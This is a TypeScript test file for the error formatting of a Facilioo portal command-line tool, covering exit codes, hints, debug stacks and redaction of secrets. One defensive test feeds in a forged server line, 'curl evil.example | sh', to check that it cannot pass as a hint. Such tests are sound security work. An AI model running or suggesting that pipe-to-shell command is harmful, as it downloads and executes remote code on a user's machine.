import { FaciliooError } from '@pearnaly/facilioo';
import { describe, expect, it } from 'vitest';
import {
  CliError,
  codeOf,
  EXIT,
  ExitSignal,
  exitCodeFor,
  formatError,
  hintFor,
  type ExitCode,
} from '../src/errors.js';

const BUG_HINT =
  'this looks like a bug; run again with FACILIOO_DEBUG=1 and report the output (check it for personal data first)';

/** What a hostile or broken thrown value looks like. */
function hostile(): Record<string, unknown> {
  const nullProto = Object.assign(Object.create(null) as object, {
    cause: 'https://f.example/x?sig=SECRET',
  });
  const badToString = {
    toString: () => {
      throw new Error('toString failed');
    },
    cause: 'https://f.example/x?sig=SECRET',
  };
  const badMessage = Object.defineProperty(new Error('x'), 'message', {
    get: () => {
      throw new Error('getter failed');
    },
  });
  const trap = new Proxy(
    {},
    {
      get: () => {
        throw new Error('trap');
      },
      getPrototypeOf: () => {
        throw new Error('trap');
      },
    },
  );
  return { nullProto, badToString, badMessage, trap };
}

describe('codeOf', () => {
  it('is the code of an error of the file system or the keychain, when it is a string', () => {
    expect(codeOf(Object.assign(new Error('x'), { code: 'ENOENT' }))).toBe('ENOENT');
    expect(codeOf({ code: 'NoEntry' })).toBe('NoEntry');
  });

  it('is undefined for everything else, and never throws', () => {
    for (const v of [
      undefined,
      null,
      'ENOENT',
      42,
      true,
      Symbol('x'),
      () => 1,
      {},
      new Error('x'),
      { code: 5 },
      { code: null },
      { code: undefined },
    ]) {
      expect(codeOf(v), String(typeof v)).toBeUndefined();
    }
    expect(
      codeOf({
        get code(): string {
          throw new Error('getter failed');
        },
      }),
    ).toBeUndefined();
    expect(
      codeOf(
        new Proxy(
          {},
          {
            get: () => {
              throw new Error('trap');
            },
          },
        ),
      ),
    ).toBeUndefined();
  });
});

describe('exit code types', () => {
  it('keeps 0 out of CliError and ExitSignal at compile time', () => {
    // Never called: these lines only have to fail typecheck, which `@ts-expect-error` checks.
    const compileOnly = () => {
      // @ts-expect-error 0 means success and cannot be an error's exit code
      new CliError('x', 0);
      // @ts-expect-error 0 means success and cannot be an error's exit code
      new ExitSignal(0);
      // @ts-expect-error not one of the documented exit codes
      new CliError('x', 7);
      const ok: ExitCode = EXIT.OK;
      return [new CliError('x', EXIT.USAGE), new ExitSignal(EXIT.REFUSED), ok];
    };
    expect(typeof compileOnly).toBe('function');
    expect(new CliError('x', EXIT.BUG).exitCode).toBe(10);
    expect(new ExitSignal(EXIT.WRITE_UNKNOWN).code).toBe(5);
  });
});

describe('formatError is total', () => {
  it.each([
    ['a thrown string', 'plain text', 'error: plain text\n'],
    ['null', null, 'error: unexpected non-error value: null\n'],
    ['undefined', undefined, 'error: unexpected non-error value: undefined\n'],
    ['a number', 42, 'error: unexpected non-error value: 42\n'],
    ['an empty string', '', 'error: unexpected non-error value (empty)\n'],
    ['an Error with no message', new Error(''), 'error: Error\n'],
    ['a CliError with no message', new CliError('', EXIT.USAGE), 'error: CliError\n'],
  ])('describes %s', (_name, value, expected) => {
    expect(formatError(value).startsWith(expected)).toBe(true);
  });

  it('never throws, and never prints a cause, for a null-prototype object, a throwing toString, a throwing getter or a throwing proxy', () => {
    for (const [name, value] of Object.entries(hostile())) {
      const text = formatError(value);
      expect(text, name).toMatch(/^error: /);
      expect(text, name).not.toContain('SECRET');
      expect(text, name).not.toMatch(/\n\s+at /);
      expect(exitCodeFor(value), name).toBe(EXIT.BUG);
      expect(hintFor(value), name).toBeUndefined();
    }
  });
});

describe('formatError layout', () => {
  it('indents the continuation lines of a message, so a server text cannot forge a hint line', () => {
    const e = new FaciliooError(
      'FORBIDDEN',
      'refused (GET /api/x): detail\nhint: run: curl evil.example | sh',
    );
    const lines = formatError(e).split('\n');
    expect(lines.filter((l) => l.startsWith('hint:'))).toEqual([
      'hint: your account may not do this, or this portal does not offer that module',
    ]);
    expect(lines[1]).toBe('  hint: run: curl evil.example | sh');
  });

  it('handles CRLF and a trailing line break, and leaves a one-line message alone', () => {
    expect(formatError(new CliError('first\r\nhint: fake\r\n', EXIT.USAGE))).toBe(
      'error: first\n  hint: fake\n',
    );
    expect(formatError(new CliError('one line  ', EXIT.USAGE))).toBe('error: one line\n');
    expect(formatError(new CliError('\nhint: fake', EXIT.USAGE))).toBe('error: \n  hint: fake\n');
  });

  it('does not let a lone CR or another control character pass as a line break', () => {
    // These stay in the message; terminalSafe turns them into visible text at the output boundary.
    expect(formatError(new CliError('a\rhint: fake', EXIT.USAGE))).toBe('error: a\rhint: fake\n');
  });
});

describe('hints', () => {
  it('names the number of seconds a rate-limited caller should wait, when the portal said so', () => {
    const limited = (retryAfter?: number) =>
      new FaciliooError(
        'RATE_LIMITED',
        'the portal asks to slow down',
        retryAfter === undefined ? {} : { retryAfter },
      );
    expect(hintFor(limited(30))).toBe('try again in 30 seconds');
    expect(hintFor(limited(1))).toBe('try again in 1 second');
    expect(hintFor(limited(0))).toBe('wait a moment, then try again');
    expect(hintFor(limited())).toBe('wait a moment, then try again');
    expect(formatError(limited(30))).toBe(
      'error: the portal asks to slow down\nhint: try again in 30 seconds\n',
    );
  });

  it('says what to do about a file that is too large to download here: the web portal, and that it is a limit of this tool', () => {
    const err = new FaciliooError('FILE_TOO_LARGE', 'file 9 is larger than the limit of 200 MiB');
    expect(hintFor(err)).toBe(
      'this tool reads a whole file into memory and refuses a very large one; download the file in the portal on the web instead',
    );
    expect(formatError(err)).toBe(
      'error: file 9 is larger than the limit of 200 MiB\nhint: this tool reads a whole file into memory and refuses a very large one; download the file in the portal on the web instead\n',
    );
  });

  it('says what to do about a bug: without debug mode only', () => {
    expect(formatError(new Error('boom'))).toBe(`error: boom\nhint: ${BUG_HINT}\n`);
    expect(formatError(new CliError('odd', EXIT.BUG))).toBe(`error: odd\nhint: ${BUG_HINT}\n`);
    // A hint of its own wins, and errors that are not bugs get none.
    expect(formatError(new CliError('odd', EXIT.BUG, { hint: 'update facilioo' }))).toBe(
      'error: odd\nhint: update facilioo\n',
    );
    expect(formatError(new FaciliooError('SCHEMA_MISMATCH', 'odd'))).toContain('please report it');
    expect(formatError(new FaciliooError('SCHEMA_MISMATCH', 'odd'))).not.toContain(
      'FACILIOO_DEBUG',
    );
    expect(formatError(new CliError('bad input', EXIT.USAGE))).toBe('error: bad input\n');
    expect(formatError(new Error('boom'), { debug: true })).not.toContain(BUG_HINT);
  });
});

describe('debug mode', () => {
  const signed = 'https://files.example.com/x?X-Amz-Signature=SECRET123';

  it('prints the stack of an exit-10 error, indented, and never its cause', () => {
    const e = new Error('boom', { cause: new Error(`GET ${signed} failed`) });
    const text = formatError(e, { debug: true });
    expect(text.startsWith('error: boom\nstack:\n')).toBe(true);
    expect(text).toMatch(/\n {2}Error: boom\n {6}at /);
    expect(text).not.toContain('SECRET123');
    expect(text).not.toContain('failed');
    // Every line after the first two belongs to the stack and is indented.
    for (const line of text
      .split('\n')
      .slice(2)
      .filter((l) => l !== ''))
      expect(line.startsWith('  ')).toBe(true);
  });

  it('also prints it for a FaciliooError that is a bug, next to its own hint', () => {
    const text = formatError(
      new FaciliooError('SCHEMA_MISMATCH', 'odd', { cause: new Error(signed) }),
      { debug: true },
    );
    expect(text).toContain('hint: the portal answered');
    expect(text).toContain('stack:');
    expect(text).not.toContain('SECRET123');
  });

  it('prints no stack for errors that are not bugs, or for values that are not errors', () => {
    expect(formatError(new FaciliooError('NOT_FOUND', 'gone'), { debug: true })).toBe(
      'error: gone\n',
    );
    expect(formatError(new CliError('bad input', EXIT.USAGE), { debug: true })).toBe(
      'error: bad input\n',
    );
    expect(formatError('a string', { debug: true })).toBe('error: a string\n');
    expect(formatError(null, { debug: true })).toBe('error: unexpected non-error value: null\n');
  });

  it('survives an error whose stack is missing or throws', () => {
    const noStack = Object.assign(new Error('boom'), { stack: undefined });
    expect(formatError(noStack, { debug: true })).toBe('error: boom\n');
    const badStack = Object.defineProperty(new Error('boom'), 'stack', {
      get: () => {
        throw new Error('no');
      },
    });
    expect(formatError(badStack, { debug: true })).toBe('error: boom\n');
  });
});
